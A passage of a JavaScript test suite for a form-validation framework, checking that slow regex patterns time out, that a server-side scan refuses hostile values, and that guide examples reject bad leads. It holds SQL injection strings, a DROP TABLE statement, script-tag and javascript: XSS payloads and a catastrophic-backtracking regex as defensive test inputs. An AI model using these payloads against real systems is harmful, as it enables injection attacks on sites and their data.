  // A pattern that takes minutes on 40 letters and an exclamation mark: if any place tried it, the check would not end.
  // Each place is run with a time limit, and none of the three answers is allowed to hold the rule regex.
  const hard = '(a+)+b'
  const forty = 'a'.repeat(40) + '!'
  const entries = [
    { type: 'text', required: true, rules: [{ rule: 'max', value: 10, counts: 'characters' }, { rule: 'regex', value: hard }] },
    { type: 'email', required: true, rules: [{ rule: 'email' }, { rule: 'regex', value: hard }] },
    { type: 'url', required: true, rules: [{ rule: 'url' }, { rule: 'regex', value: hard }] },
    { type: 'email', required: true, rules: [{ rule: 'email' }, { rule: 'max', value: 10, counts: 'characters' }, { rule: 'regex', value: hard }] },
  ]
  const wanted = [['max'], ['email'], ['url'], ['email', 'max']]
  const childFile = (name, text) => { const file = path.join(tmp, name); fs.writeFileSync(file, text); return file }
  {
    const file = childFile('browser-hard.mjs', 'import { checkValue } from ' + JSON.stringify(pathToFileURL(rulesTs).href) + '\nconst entries = ' + JSON.stringify(entries) + '\nconst value = ' + JSON.stringify(forty) +
      '\nconsole.log(JSON.stringify(entries.map((entry) => checkValue(entry, value).map((refusal) => refusal.rule))))\n')
    const outcome = inChild(file, 20000)
    expect(outcome.value !== undefined && same(outcome.value, wanted), 'the browser does not try a pattern that takes minutes on a value that is too long or is no address', shown(outcome))
  }
  if (tool) {
    const files = ['core1.js', 'core2.js'].map((name) => path.join(root, 'ide-src', name))
    const file = childFile('tool-hard.mjs', "import fs from 'node:fs'\nimport vm from 'node:vm'\nconst files = " + JSON.stringify(files) +
      "\nconst { ruleFailures } = vm.runInThisContext('(function () {\\n' + files.map((file) => fs.readFileSync(file, 'utf8')).join('\\n') + '\\nreturn { ruleFailures }\\n})()')\nconst entries = " + JSON.stringify(entries) + '\nconst value = ' + JSON.stringify(forty) +
      '\nconsole.log(JSON.stringify(entries.map((entry) => ruleFailures(entry, value))))\n')
    const outcome = inChild(file, 20000)
    expect(outcome.value !== undefined && same(outcome.value, wanted), 'the tool does not try a pattern that takes minutes on a value that is too long or is no address', shown(outcome))
  }
  {
    let results = null
    try { results = python(entries.map((entry) => ({ do: 'check_value', entry, value: forty })), { timeout: 20000 }) } catch (error) { fail('the server does not try a pattern that takes minutes on a value that is too long or is no address', messageOf(error)) }
    if (results) expect(same(results.map(listOfNames), wanted), 'the server does not try a pattern that takes minutes on a value that is too long or is no address', shown(results))
  }
})

// ================================================================ 10. the scan: no pattern of it is slow
await section('10. the scan, and each of its patterns alone, on each long text, answers within one second', async () => {
  // The server scans every value of type text, email or url, and a column may have no maximum: a value may be as long as the server reads a request (1 MiB).
  // The file of long texts holds texts made to hurt the patterns (a quote and spaces, <script and letters, ...). Each pattern is run on each of them alone,
  // with the flags of the scan, and the scan with all of them, in python, which is the only place that scans.
  if (!fs.existsSync(slowTextsPath)) { fail('scan-slow-texts.json is next to vectors.json', 'the file does not exist'); return }
  const slow = JSON.parse(fs.readFileSync(slowTextsPath, 'utf8'))
  const slowNames = Object.keys(slow)
  // the number of texts is the one that the file holds: a new text in the file is run on every pattern, and counted here
  expect(slowNames.length > 0 && slowNames.every((name) => typeof slow[name] === 'string' && slow[name].length >= 100000),
    'the file of long texts holds ' + slowNames.length + ' texts of 100000 characters each', slowNames.length + ' texts')
  const LIMIT = 1000        // milliseconds that an answer may take
  const REPORT = 200        // over this many milliseconds a time is said, to be reported
  const round = (ms) => Math.round(ms * 10) / 10
  const slowestOf = (answers) => answers.reduce((a, b) => (b.ms > a.ms ? b : a), answers[0])
  const told = (a) => round(a.ms) + ' ms (' + (a.pattern ? 'pattern ' + a.pattern : 'the scan') + ' on "' + a.name + '")'
  const results = python([{ do: 'scan_times', file: slowTextsPath, patterns: PATTERNS }], { timeout: 170000 })
  const answers = results[0] && results[0].value
  if (!answers) { fail('the scan and its patterns answer on every long text', shown(results)); return }
  const scan = answers.filter((a) => a.pattern === 0)
  const slowestScan = slowestOf(scan)
  expect(scan.length === slowNames.length && slowestScan.ms < LIMIT, 'the scan answers within one second on each of the ' + slowNames.length + ' long texts: the slowest is ' + told(slowestScan), shown(slowestScan))
  if (slowestScan.ms > REPORT) line('      note: over ' + REPORT + ' ms, to report: ' + told(slowestScan))
  const alone = answers.filter((a) => a.pattern > 0)
  const slowestAlone = slowestOf(alone)
  expect(alone.length === slowNames.length * PATTERNS.length && slowestAlone.ms < LIMIT,
    'each pattern alone answers within one second on each long text: the slowest is ' + told(slowestAlone) + '; the slowest of each pattern in ms: ' + PATTERNS.map((p, i) => round(slowestOf(alone.filter((a) => a.pattern === i + 1)).ms)).join(', '), shown(slowestAlone))
  // the scan finds a long text exactly when one of its patterns does
  const found = new Map()
  for (const a of alone) found.set(a.name, found.get(a.name) || a.found)
  const differing = scan.filter((a) => a.found !== found.get(a.name)).map((a) => a.name)
  expect(differing.length === 0, 'the scan finds a long text exactly when one of its patterns does', differing.slice(0, 5).join('; '))
  // and the slowest kinds, ten times as long (the largest request that the server reads): the time grows with the length, and no faster
  const slowestNames = [...scan].sort((a, b) => b.ms - a.ms).slice(0, 5).map((a) => a.name)
  const longer = {}
  for (const name of slowestNames) longer[name] = slow[name].slice(0, 50) + slow[name].slice(50, -50).repeat(10) + slow[name].slice(-50)
  const longerPath = path.join(tmp, 'longer-texts.json')
  fs.writeFileSync(longerPath, JSON.stringify(longer))
  const big = python([{ do: 'scan_times', file: longerPath, patterns: [] }], { timeout: 170000 })[0]
  const bigSlowest = big && big.value ? slowestOf(big.value) : null
  expect(!!bigSlowest && big.value.length === 5 && Object.values(longer).every((text) => text.length >= 990000) && bigSlowest.ms < 5 * LIMIT,
    'the scan answers within five seconds on texts of ten times the length, made of the five slowest: the slowest is ' + (bigSlowest ? told(bigSlowest) : ''), shown(big))
})

// ================================================================ 11. the three examples of the guide
// The guide of the technology gives three examples of the fixed forms in Python: a function with an add line, a table with a rule in words, and a
// database. A builder copies the shape of them, so here they are run as they stand. Each is taken out of the guide by its
// first line, and the three are laid out as a project holds them (api/functions, api/tables, api/databases), next to the ready-made folder
// api/kavana/ of the template and the file of rules that the tool makes from the source under sample/src/. A second function, emailTheOwner, is
// written here in the same fixed form: it only notes in a list that it ran, and it is the proof that a lead that is refused never reaches the
// first line of a function (no e-mail would go out).
await section('11. the three examples of the guide, as they stand, run with the file of rules that the tool makes', async () => {
  if (!tool || !tool.analyze) { fail('the tool of stage 1 is not there', 'ide-src/core1.js and core2.js were not found'); return }
  const guidePath = path.join(root, '..', 'claude-plugin', 'skills', 'kavana', 'reference', 'stacks', 'vue-python.md')
  // an example is the text of its block of python, with plain line ends (a guide that is written with CRLF line ends gives the same text)
  const guideLines = fs.readFileSync(guidePath, 'utf8').replace(/\r\n?/g, '\n').split('\n')
  const blocks = []
  for (let i = 0; i < guideLines.length; i++) {
    if (guideLines[i] !== '```python') continue
    let end = i + 1
    while (end < guideLines.length && guideLines[end] !== '```') end++
    blocks.push(guideLines.slice(i + 1, end).join('\n') + '\n')
    i = end
  }
  const exampleOf = (unit) => {
    const found = blocks.filter((text) => text.startsWith('# kavana:unit ' + unit + '\n'))
    if (found.length !== 1) throw new Error('the guide holds ' + found.length + ' blocks of python that start with "# kavana:unit ' + unit + '", and it should hold one')
    return found[0]
  }
  const EMAIL_THE_OWNER = `# kavana:unit function:emailTheOwner
from kavana.rules import arrived

ran = []


# kavana:clause signature
def emailTheOwner(lead):
    lead = arrived("Lead", lead)
    # kavana:end

    # kavana:clause line:1
    ran.append(lead)
    # kavana:end
`

  // ---- the source, and the file of rules that the tool makes from it
  const sourceFolder = path.join(here, 'sample', 'src')
  const source = {}
  for (const name of fs.readdirSync(sourceFolder).filter((file) => file.endsWith('.kav')).sort()) source[name] = fs.readFileSync(path.join(sourceFolder, name), 'utf8')
  const analyzed = tool.analyze(source)
  const errors = Object.entries(analyzed.files).flatMap(([name, file]) => file.diags.filter((d) => d.sev === 'error').map((d) => name + ' ' + d.code + ': ' + d.msg))
  expect(Object.keys(source).length > 0 && errors.length === 0, 'the source under sample/src (' + Object.keys(source).join(', ') + ') passes stage 1 of the tool with no error', errors.slice(0, 3).join(' | '))
  const rulesText = tool.rulesFileText(analyzed)
  expect(rulesText === fs.readFileSync(samplePath, 'utf8'), 'the file of rules that the tool makes from that source is sample/rules.json, byte for byte')
  expect(same(Object.keys(JSON.parse(rulesText).callbacks).sort(), ['emailTheOwner', 'saveTheLead']),
    'the page with the form names both callbacks, so the file of rules holds both', shown(JSON.parse(rulesText).callbacks))
  // the server scans every value of type text, email or url, and of no other type: the rule scan stands on those columns and on no other
  const scanned = tool.analyze({ 'backend.kav': '@sqlite\ndatabase D {\n    table T "Every type." {\n' +
    ['text', 'email', 'url', 'color', 'date', 'image', 'number', 'money', 'ms', 'bool'].map((type) => '        a_' + type + ': ' + type + ' "One."\n').join('') + '    }\n}\n' })
  const scannedColumns = (JSON.parse(tool.rulesFileText(scanned)).tables.T || []).filter((column) => column.rules.some((rule) => rule.rule === 'scan')).map((column) => column.column)
  expect(same(scannedColumns, ['a_text', 'a_email', 'a_url']), 'the file of rules that the tool makes has the scan on every column of type text, email or url, and on no other', shown(scannedColumns))
  const PATTERN_OF = Object.fromEntries(JSON.parse(rulesText).shapes.Lead.map((entry) => [entry.field, (entry.rules.find((rule) => rule.rule === 'regex') || {}).value]))

  // ---- the project, as the guide lays it out
  const project = path.join(tmp, 'guide-project')
  const api = path.join(project, 'api')
  const place = (relative, text) => {
    const file = path.join(api, ...relative.split('/'))
    fs.mkdirSync(path.dirname(file), { recursive: true })
    fs.writeFileSync(file, text)
    return file
  }
  // the ready-made folder of the template, as it stands (rules.py and db.py), and the file of rules that the tool makes next to them
  fs.cpSync(path.join(apiFolder, 'kavana'), path.join(api, 'kavana'), { recursive: true, filter: (file) => !/__pycache__/.test(file) })
  place('kavana/rules.json', rulesText)
  const files = {
    table: place('tables/Leads.py', exampleOf('table:Leads')),
    database: place('databases/StudioData.py', exampleOf('database:StudioData')),
    save: place('functions/saveTheLead.py', exampleOf('function:saveTheLead')),
    email: place('functions/emailTheOwner.py', EMAIL_THE_OWNER),
  }

  // ---- the leads
  const english = { name: 'Dana Levi', email: 'dana@example.com', message: 'Hello, I would like a quote for a small website.' }
  // the Hebrew is written with the numbers of its signs, so that no tool changes it on the way
  const signs = (...codes) => String.fromCodePoint(...codes)
  const hebrew = {
    name: signs(0x05d3, 0x05e0, 0x05d4, 0x20, 0x05dc, 0x05d5, 0x05d9),
    email: 'dana@example.co.il',
    message: signs(0x05e9, 0x05dc, 0x05d5, 0x05dd, 0x2c, 0x20, 0x05d0, 0x05e9, 0x05de, 0x05d7, 0x20, 0x05dc, 0x05d4, 0x05e6, 0x05e2, 0x05ea, 0x20, 0x05de, 0x05d7, 0x05d9, 0x05e8, 0x2e),
  }
  const noMessage = { name: 'Noa Katz', email: 'noa@example.com' }
  // A combining mark counts with the letter before it (the rule in words of the studio says so). The marks are written with their numbers: U+0301 is the
  // acute accent that stands apart from its letter, and U+05B9 and U+05B8 are two points of Hebrew. The names are between 2 and 60 characters, so that only
  // the rule in words decides: Jose, the accent and Garcia are 12 characters, the Hebrew name is 9, the accent and a letter are 2, the accent and Jose are 5.
  const mark = signs(0x0301)
  const accent = { name: 'Jose' + mark + ' Garcia', email: 'jose@example.com', message: 'Hola.' }
  const pointed = { name: signs(0x05e0, 0x05b9, 0x05e2, 0x05b8, 0x05d4, 0x20, 0x05dc, 0x05d5, 0x05d9), email: 'noa@example.co.il', message: 'Hello.' }
  const without = (lead, key) => Object.fromEntries(Object.entries(lead).filter(([k]) => k !== key))
  const column = (field, rule, value) => Object.assign({ field, rule }, value === undefined ? {} : { value }, { column: 'Leads.' + field })
  const pattern = (field) => column(field, 'regex', PATTERN_OF[field])
  const breaking = [
    { title: 'a name that is too short (one letter: the rule in words wants two as well)', lead: Object.assign({}, english, { name: 'D' }), refused: [column('name', 'min', 2), column('name', 'words')] },
    { title: 'a name that is too long (61 characters)', lead: Object.assign({}, english, { name: 'a'.repeat(61) }), refused: [column('name', 'max', 60)] },
    { title: 'a name with a digit (R2D2): its pattern and the rule in words both refuse it', lead: Object.assign({}, english, { name: 'R2D2' }), refused: [pattern('name'), column('name', 'words')] },
    { title: 'a name with a semicolon', lead: Object.assign({}, english, { name: 'Dana; Levi' }), refused: [pattern('name'), column('name', 'words')] },
    { title: 'a name with a tag', lead: Object.assign({}, english, { name: '<b>Dana</b>' }), refused: [pattern('name'), column('name', 'words')] },
    { title: 'a name with a line break', lead: Object.assign({}, english, { name: 'Dana\nLevi' }), refused: [pattern('name'), column('name', 'words')] },
    { title: 'a name that is an attempt: its pattern, the scan and the rule in words, in that order', lead: Object.assign({}, english, { name: "x' OR '1'='1" }), refused: [pattern('name'), column('name', 'scan'), column('name', 'words')] },
    { title: 'a name that its pattern lets through and that the scan refuses, as the rule in words does', lead: Object.assign({}, english, { name: "'--" }), refused: [column('name', 'scan'), column('name', 'words')] },
    { title: 'a name of signs that its pattern and the scan let through and that are no letters: only the rule in words refuses it', lead: Object.assign({}, english, { name: '--' }), refused: [column('name', 'words')] },
    { title: 'an e-mail address that is no address', lead: Object.assign({}, english, { email: 'dana.example.com' }), refused: [column('email', 'email')] },
    { title: 'a message that is too long (2001 characters)', lead: Object.assign({}, english, { message: 'x'.repeat(2001) }), refused: [column('message', 'max', 2000)] },
    { title: 'a message with a tag: its pattern refuses it, and the scan lets it pass', lead: Object.assign({}, english, { message: 'Hi <b>there</b>' }), refused: [pattern('message')] },
    { title: 'a message with a script tag: its pattern and the scan', lead: Object.assign({}, english, { message: '<script>alert(1)</script>' }), refused: [pattern('message'), column('message', 'scan')] },
    { title: 'a message with a closing tag', lead: Object.assign({}, english, { message: 'Thanks </p>' }), refused: [pattern('message')] },
    { title: 'a message with a javascript: address', lead: Object.assign({}, english, { message: 'Click javascript:alert(1)' }), refused: [column('message', 'scan')] },
    { title: 'a message with a second statement of SQL: the scan refuses it', lead: Object.assign({}, english, { message: 'SELECT * FROM leads; DROP TABLE leads' }), refused: [column('message', 'scan')] },
    { title: 'a name that starts with a combining mark (no letter before it): only the rule in words refuses it', lead: Object.assign({}, english, { name: mark + 'Jose' }), refused: [column('name', 'words')] },
    { title: 'a name of one letter and one combining mark (two characters, one letter: the rule in words asks for two)', lead: Object.assign({}, english, { name: 'a' + mark }), refused: [column('name', 'words')] },
    { title: 'a name that is missing', lead: without(english, 'name'), refused: [{ field: 'name', rule: 'required' }] },
    { title: 'an e-mail address that is missing', lead: without(english, 'email'), refused: [{ field: 'email', rule: 'required' }] },
  ]
  const straight = (name, email, message) => ({ do: 'raw', sql: 'INSERT INTO "Leads" ("name", "email", "message", "received") VALUES (?, ?, ?, ?)', values: [name, email, message, '2026-12-14T10:00:00+00:00'] })
  const direct = [
    { title: 'a name of one character', operation: straight('D', 'dana@example.com', null) },
    { title: 'a name of 61 characters', operation: straight('a'.repeat(61), 'dana@example.com', null) },
    { title: 'a message of 2001 characters', operation: straight('Dana', 'dana@example.com', 'x'.repeat(2001)) },
    { title: 'a name that is NULL', operation: straight(null, 'dana@example.com', null) },
  ]

  // ---- one python process: the files are loaded as a server imports them, the tables are created, and the leads are sent to both functions
  const list = []
  const add = (operation) => { list.push(operation); return list.length - 1 }
  const unit = (module, file) => add({ do: 'unit', module, path: file })
  const callSave = (lead) => add({ do: 'call', module: 'function_saveTheLead', function: 'saveTheLead', args: [lead] })
  const callEmail = (lead) => add({ do: 'call', module: 'function_emailTheOwner', function: 'emailTheOwner', args: [lead] })
  const count = () => add({ do: 'rows', sql: 'SELECT count(*) AS n FROM "Leads"', values: [] })
  const stored = () => add({ do: 'rows', sql: 'SELECT "name", "email", "message", "received" FROM "Leads" ORDER BY rowid', values: [] })
  const ran = () => add({ do: 'unit_name', module: 'function_emailTheOwner', name: 'ran' })
  const at = {
    table: unit('table_Leads', files.table),
    database: unit('database_StudioData', files.database),
    save: unit('function_saveTheLead', files.save),
    email: unit('function_emailTheOwner', files.email),
    engine: add({ do: 'unit_name', module: 'database_StudioData', name: 'ENGINE' }),
    tables: add({ do: 'unit_name', module: 'database_StudioData', name: 'TABLES' }),
    create: add({ do: 'create_all' }),
    schema: add({ do: 'rows', sql: 'SELECT name, sql FROM sqlite_master WHERE type = ? ORDER BY name', values: ['table'] }),
  }
  // A case is judged by what it did itself: the rows of Leads and the list of emailTheOwner are read before it and after it. So a lead that is refused when
  // it should have been taken does not move the numbers of the cases after it.
  const snapshot = () => ({ count: count(), ran: ran() })
  let latest = snapshot()
  const good = [
    { title: 'a good lead with an English name', lead: english },
    { title: 'a good lead with a Hebrew name, address and message', lead: hebrew },
    { title: 'a good lead with no message', lead: noMessage },
    { title: 'a good lead whose name has a letter and a combining mark (Jose, U+0301, Garcia)', lead: accent },
    { title: 'a good lead whose name is Hebrew with points', lead: pointed },
    { title: 'a good lead whose name has a hyphen, an apostrophe and dots', lead: { name: "Anne-Marie O'Brien Jr.", email: 'anne.marie+news@example.co.il', message: 'Hello.' } },
    { title: 'a good lead whose message has a quote and a dash', lead: { name: 'Noa Katz', email: 'noa@example.com', message: "I'd like a quote -- call me" } },
    { title: 'a good lead whose message has words of SQL: stored as it came', lead: { name: 'Noa Katz', email: 'noa@example.com', message: 'Please select a date, and drop me a line from your table.' } },
    { title: 'a good lead whose message has a < that opens no tag', lead: { name: 'Noa Katz', email: 'noa@example.com', message: 'a < b and 3 > 2, and I <3 this' } },
  ]
  for (const g of good) { g.before = latest; Object.assign(g, { save: callSave(g.lead), email: callEmail(g.lead), stored: stored() }); latest = g.after = snapshot() }
  for (const b of breaking) { b.before = latest; Object.assign(b, { save: callSave(b.lead), email: callEmail(b.lead) }); latest = b.after = snapshot() }
  for (const d of direct) { d.before = latest; Object.assign(d, { run: add(d.operation) }); latest = d.after = snapshot() }
  // PRAGMA temp_store drops every TEMP trigger of a connection, and the guard of db.py is made of those: it has to be put back
  const afterPragma = ['MEMORY', 'FILE'].map((where) => {
    const c = { title: 'after PRAGMA temp_store = ' + where, before: latest }
    add({ do: 'run', sql: 'PRAGMA temp_store = ' + where, values: [] })
    c.run = add({ do: 'run', sql: 'INSERT INTO "Leads" ("name", "email", "message", "received") VALUES (?, ?, ?, ?)', values: ['Dana', 'dana@example.com', "' or 1=1 --", '2026-12-14T10:00:00+00:00'] })
    latest = c.after = snapshot()
    return c
  })
  at.control = add(straight('Dana', 'dana@example.com', null))
  at.recorded = add({ do: 'recorded' })
  at.after = stored()
  const databaseFile = path.join(project, 'data.sqlite')
  const results = python(list, { api, env: { KAVANA_DATABASE: databaseFile } })
  const got = (i) => results[i]
  const rowsOf = (i) => (got(i) && Array.isArray(got(i).value) ? got(i).value : [])
  const countOf = (i) => (got(i) && got(i).value && got(i).value[0] ? got(i).value[0].n : got(i))
  const isoTime = /^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}(\.\d+)?\+00:00$/
  const rowsAdded = (c) => countOf(c.after.count) - countOf(c.before.count)
  // what emailTheOwner noted while the case ran
  const noted = (c) => (got(c.after.ran).value || []).slice((got(c.before.ran).value || []).length)

  each('the four files load as a server imports them: the table, the database, and the two functions, with no error', [
    { title: 'the table file', at: at.table }, { title: 'the database file', at: at.database }, { title: 'the file of saveTheLead', at: at.save }, { title: 'the file of emailTheOwner', at: at.email },
  ], (c) => differs(got(c.at), { value: null }))
  expect(same(got(at.engine), { value: 'sqlite' }) && same(got(at.tables), { value: ['Leads'] }),
    'the database file says its engine and its tables: sqlite, and Leads', shown([got(at.engine), got(at.tables)]))
  expect(same(got(at.create), { value: null }) && same(rowsOf(at.schema).map((row) => row.name), ['Leads']),
    'create_all makes the table that the table file declares, and the database holds that table only (the one that the database file lists)', shown([got(at.create), got(at.schema)]))
  const schema = (rowsOf(at.schema)[0] || {}).sql || ''
  const constraints = sample.tables.Leads.flatMap((entry) => tool.engineConstraints('sqlite', { name: entry.column, rules: entry.rules }))
  const places = constraints.map((text) => schema.indexOf(text))
  expect(constraints.length === 3 && places.every((place, i) => place >= 0 && (i === 0 || place > places[i - 1])) && schema.split('CHECK (').length - 1 === 3,
    'the schema of Leads holds the three constraints that the tool gives for its rules, in their order, and no other: ' + constraints.join(', '), shown(schema))

  each('a lead that is good is taken by both functions, one row is written, and it holds the values as given', good, (g) => {
    const rows = rowsOf(g.stored)
    const row = rows[rows.length - 1] || {}
    const asGiven = { name: g.lead.name, email: g.lead.email, message: 'message' in g.lead ? g.lead.message : null }
    return differs(got(g.save), { value: null }) || differs(got(g.email), { value: null }) || differs(rowsAdded(g), 1) ||
      differs({ name: row.name, email: row.email, message: row.message }, asGiven) ||
      (typeof row.received === 'string' && isoTime.test(row.received) ? null : 'the row holds no time of arrival: ' + shown(row.received)) ||
      differs(noted(g), [asGiven])
  })
  const missing = good.find((g) => g.lead === noMessage)
  const missingRows = rowsOf(missing.stored)
  expect((missingRows[missingRows.length - 1] || {}).message === null && same(noted(missing)[0], { name: noMessage.name, email: noMessage.email, message: null }),
    'a message that is missing is taken: the row holds NULL, and emailTheOwner got None', shown(missingRows[missingRows.length - 1]))

  each('a lead that breaks a rule: saveTheLead refuses it by field and rule, no row is written, and emailTheOwner refuses the same lead before its first line', breaking, (b) =>
    differs(got(b.save), refusedAnswer(b.refused)) || differs(got(b.email), refusedAnswer(b.refused)) || differs(rowsAdded(b), 0) || differs(noted(b), []))

  expect(same(got(at.recorded), { value: { words: ['Leads.name'] } }), 'loading the table file records the function of the rule in words of the name, and nothing else: the scan needs no function', shown(got(at.recorded)))
  each('after the statement that drops the guard, db.run still refuses an attack, and no row is written', afterPragma, (c) =>
    differs(got(c.run), refusedAnswer([{ field: 'message', rule: 'scan' }])) || differs(rowsAdded(c), 0))
  each('a row that breaks a constraint, written around every check of the project, is refused by SQLite itself', direct, (d) => {
    const answer = got(d.run)
    if (!answer || typeof answer.integrity !== 'string') return 'expected SQLite to refuse the row (an integrity error), got ' + shown(answer)
    if (!/^(CHECK|NOT NULL) constraint failed/.test(answer.integrity)) return 'the refusal does not name a constraint: ' + shown(answer.integrity)
    return differs(rowsAdded(d), 0)
  })
  expect(same(got(at.control), { value: 1 }) && rowsOf(at.after).length === countOf(latest.count) + 1,
    'the same statement with a good value is taken: the refusals above are of the constraints and of nothing else in the statement', shown([got(at.control), rowsOf(at.after).length]))

  // ---- the table file is not loaded, so the rule in words has no code: a lead never passes silently
  const unbuilt = []
  const addB = (operation) => { unbuilt.push(operation); return unbuilt.length - 1 }
  const unbuiltAt = {
    save: addB({ do: 'unit', module: 'function_saveTheLead', path: files.save }),
    email: addB({ do: 'unit', module: 'function_emailTheOwner', path: files.email }),
    arrivedGood: addB({ do: 'arrived', shape: 'Lead', values: english }),
    arrivedShort: addB({ do: 'arrived', shape: 'Lead', values: Object.assign({}, english, { name: 'D' }) }),
    callSave: addB({ do: 'call', module: 'function_saveTheLead', function: 'saveTheLead', args: [english] }),
    callEmail: addB({ do: 'call', module: 'function_emailTheOwner', function: 'emailTheOwner', args: [english] }),
    tables: addB({ do: 'rows', sql: 'SELECT name FROM sqlite_master WHERE type = ?', values: ['table'] }),
    ran: addB({ do: 'unit_name', module: 'function_emailTheOwner', name: 'ran' }),
  }
  const unbuiltResults = python(unbuilt, { api, env: { KAVANA_DATABASE: path.join(project, 'unbuilt.sqlite') } })
  each('with the table file not loaded, no lead passes: the rule in words has no code, and arrived stops with an error that names it', [
    { title: 'arrived, a good lead', at: unbuiltAt.arrivedGood }, { title: 'arrived, a lead that is refused for its name', at: unbuiltAt.arrivedShort },
    { title: 'saveTheLead, a good lead', at: unbuiltAt.callSave }, { title: 'emailTheOwner, a good lead', at: unbuiltAt.callEmail },
  ], (c) => differs(unbuiltResults[c.at], NO_CODE))
  expect(same(unbuiltResults[unbuiltAt.tables], { value: [] }) && same(unbuiltResults[unbuiltAt.ran], { value: [] }),
    'and nothing was written or sent on the way: the database holds no table, and emailTheOwner noted nothing', shown([unbuiltResults[unbuiltAt.tables], unbuiltResults[unbuiltAt.ran]]))
})

// ================================================================ 12. a value that already failed, or is empty and optional, is not given to the function of a rule in words
// The function of a rule in words is code that a builder wrote from words, and the tool never weighed how long it takes. So it is skipped in the same way
// as the pattern of a column: a value that already failed its kind, max, email or url is refused for that, its function is not called, and the answer
// names only what failed first; an empty value of an optional entry is not given to it either. The scan is skipped in the same way: the values here that
// are too long or are no address are ones that it would refuse. Four functions, one for each of four columns, are written into a file here. Each says no
// to a value that holds a digit and notes every value that it is given in a list of its own, and the file is loaded as a server loads a unit (as section 11
// does), so that a case can tell what each function was given. A case is judged by what it did itself: each list is read before it and after it.
await section('12. a value that already failed, or is empty and optional, is not given to the function of a rule in words, nor scanned', async () => {
  const functionsFile = path.join(tmp, 'functions-of-section-12.py')
  fs.writeFileSync(functionsFile, `# The functions of four rules in words. Each says no to a value that holds a digit, and notes every value that it is given.
from kavana.rules import in_words

name_calls = []
email_calls = []
site_calls = []
message_calls = []


def has_a_digit(value):
    return any(sign.isdigit() for sign in value)


@in_words("Leads.name")
def name_in_words(value):
    name_calls.append(value)
    return not has_a_digit(value)


@in_words("Leads.email")
def email_in_words(value):
    email_calls.append(value)
    return not has_a_digit(value)


@in_words("Leads.site")
def site_in_words(value):
    site_calls.append(value)
    return not has_a_digit(value)


@in_words("Leads.message")
def message_in_words(value):
    message_calls.append(value)
    return not has_a_digit(value)
`)
  // a column with a maximum of 10, a column of the type email and a column of the type url, each with the scan and a rule in words, and an optional text with both
  const shortName = { type: 'text', required: true, rules: [{ rule: 'max', value: 10, counts: 'characters', column: 'Leads.name' }, { rule: 'scan', column: 'Leads.name' }, { rule: 'words', column: 'Leads.name' }] }
  const emailColumn = { type: 'email', required: true, rules: [{ rule: 'email', column: 'Leads.email' }, { rule: 'scan', column: 'Leads.email' }, { rule: 'words', column: 'Leads.email' }] }
  const urlColumn = { type: 'url', required: true, rules: [{ rule: 'url', column: 'Leads.site' }, { rule: 'scan', column: 'Leads.site' }, { rule: 'words', column: 'Leads.site' }] }
  const optionalText = { type: 'text', required: false, rules: [{ rule: 'scan', column: 'Leads.message' }, { rule: 'words', column: 'Leads.message' }] }
  // 60 characters that hold an attempt and a digit, far over a maximum of 10: the scan and the function would both refuse it. 61 characters of it: one over
  // the maximum of the name in the file of rules.
  const sixty = "x' or 1=1 " + 'a'.repeat(49) + '1'
  const sixtyOne = "x' or 1=1 " + 'a'.repeat(50) + '1'
  const nothingAsked = { name_calls: [], email_calls: [], site_calls: [], message_calls: [] }

  const list = []
  const add = (operation) => { list.push(operation); return list.length - 1 }
  const loaded = { unit: add({ do: 'unit', module: 'functions_of_section_12', path: functionsFile }), rules: add({ do: 'load', path: samplePath }), recorded: add({ do: 'recorded' }) }
  const seen = (name) => add({ do: 'unit_name', module: 'functions_of_section_12', name })
  const lists = Object.keys(nothingAsked)
  const cases = []
  // given: what each list holds after the case and did not hold before it; a list that is not named holds nothing new
  const tryIt = (title, operation, expected, given) => {
    const before = lists.map(seen)
    const result = add(operation)
    cases.push({ title, before, result, after: lists.map(seen), expected, given: Object.assign({}, nothingAsked, given) })
  }
  tryIt('a column with @max(10), the scan and a rule in words: a value of 60 characters is refused for its length only: it is not scanned and no function is called',
    { do: 'check_value', entry: shortName, value: sixty }, { value: [{ rule: 'max', value: 10, column: 'Leads.name' }] }, {})
  tryIt('the same column: a value of 8 characters that both refuse is refused by the scan and by the rule in words, the scan first, and the function is called once',
    { do: 'check_value', entry: shortName, value: '1 or 1=1' }, { value: [{ rule: 'scan', column: 'Leads.name' }, { rule: 'words', column: 'Leads.name' }] }, { name_calls: ['1 or 1=1'] })
  tryIt('the same column: a value of 4 characters that holds no digit passes both, and the function is called once',
    { do: 'check_value', entry: shortName, value: 'Dana' }, { value: [] }, { name_calls: ['Dana'] })
  tryIt('the type email: a value that is no address is refused for that only, though it holds an attempt, and no function is called',
    { do: 'check_value', entry: emailColumn, value: "x' or 1=1 --" }, { value: [{ rule: 'email', column: 'Leads.email' }] }, {})
  tryIt('the type url: a value that is no web address is refused for that only, though it holds an attempt, and no function is called',
    { do: 'check_value', entry: urlColumn, value: "ftp://example.com/';--" }, { value: [{ rule: 'url', column: 'Leads.site' }] }, {})
  tryIt('the type email: an address that holds a digit is an address, so the function is called, and refuses it; no address is refused by the scan',
    { do: 'check_value', entry: emailColumn, value: 'dana1@example.com' }, { value: [{ rule: 'words', column: 'Leads.email' }] },
    { email_calls: ['dana1@example.com'] })
  tryIt('the type url: a web address that holds an attempt is scanned, and given to the function, and both refuse it',
    { do: 'check_value', entry: urlColumn, value: "https://example.com/1';--" }, { value: [{ rule: 'scan', column: 'Leads.site' }, { rule: 'words', column: 'Leads.site' }] },
    { site_calls: ["https://example.com/1';--"] })
  tryIt('an optional text: a value that is empty is not given to the function',
    { do: 'check_value', entry: optionalText, value: '' }, { value: [] }, {})
  tryIt('an optional text: a value that is missing is not given to it either',
    { do: 'check_value', entry: optionalText, value: null }, { value: [] }, {})
  tryIt('an optional text: a value that holds a digit is given to the function, once, and refused',
    { do: 'check_value', entry: optionalText, value: 'Room 12' }, { value: [{ rule: 'words', column: 'Leads.message' }] }, { message_calls: ['Room 12'] })
  tryIt('arrived: a name longer than its @max that the scan and the function would refuse is refused with one refusal, max, and no function of the name is called',
    { do: 'arrived', shape: 'Lead', values: { name: sixtyOne, email: 'dana@example.com' } }, refusedAnswer([{ field: 'name', rule: 'max', value: 60, column: 'Leads.name' }]), {})
  tryIt('arrived: a name of the wrong kind is refused for its kind only, and no function of the name is called',
    { do: 'arrived', shape: 'Lead', values: { name: 5, email: 'dana@example.com' } }, refusedAnswer([{ field: 'name', rule: 'type' }]), {})
  tryIt('arrived: a message that is left empty passes, and the function of the name is called',
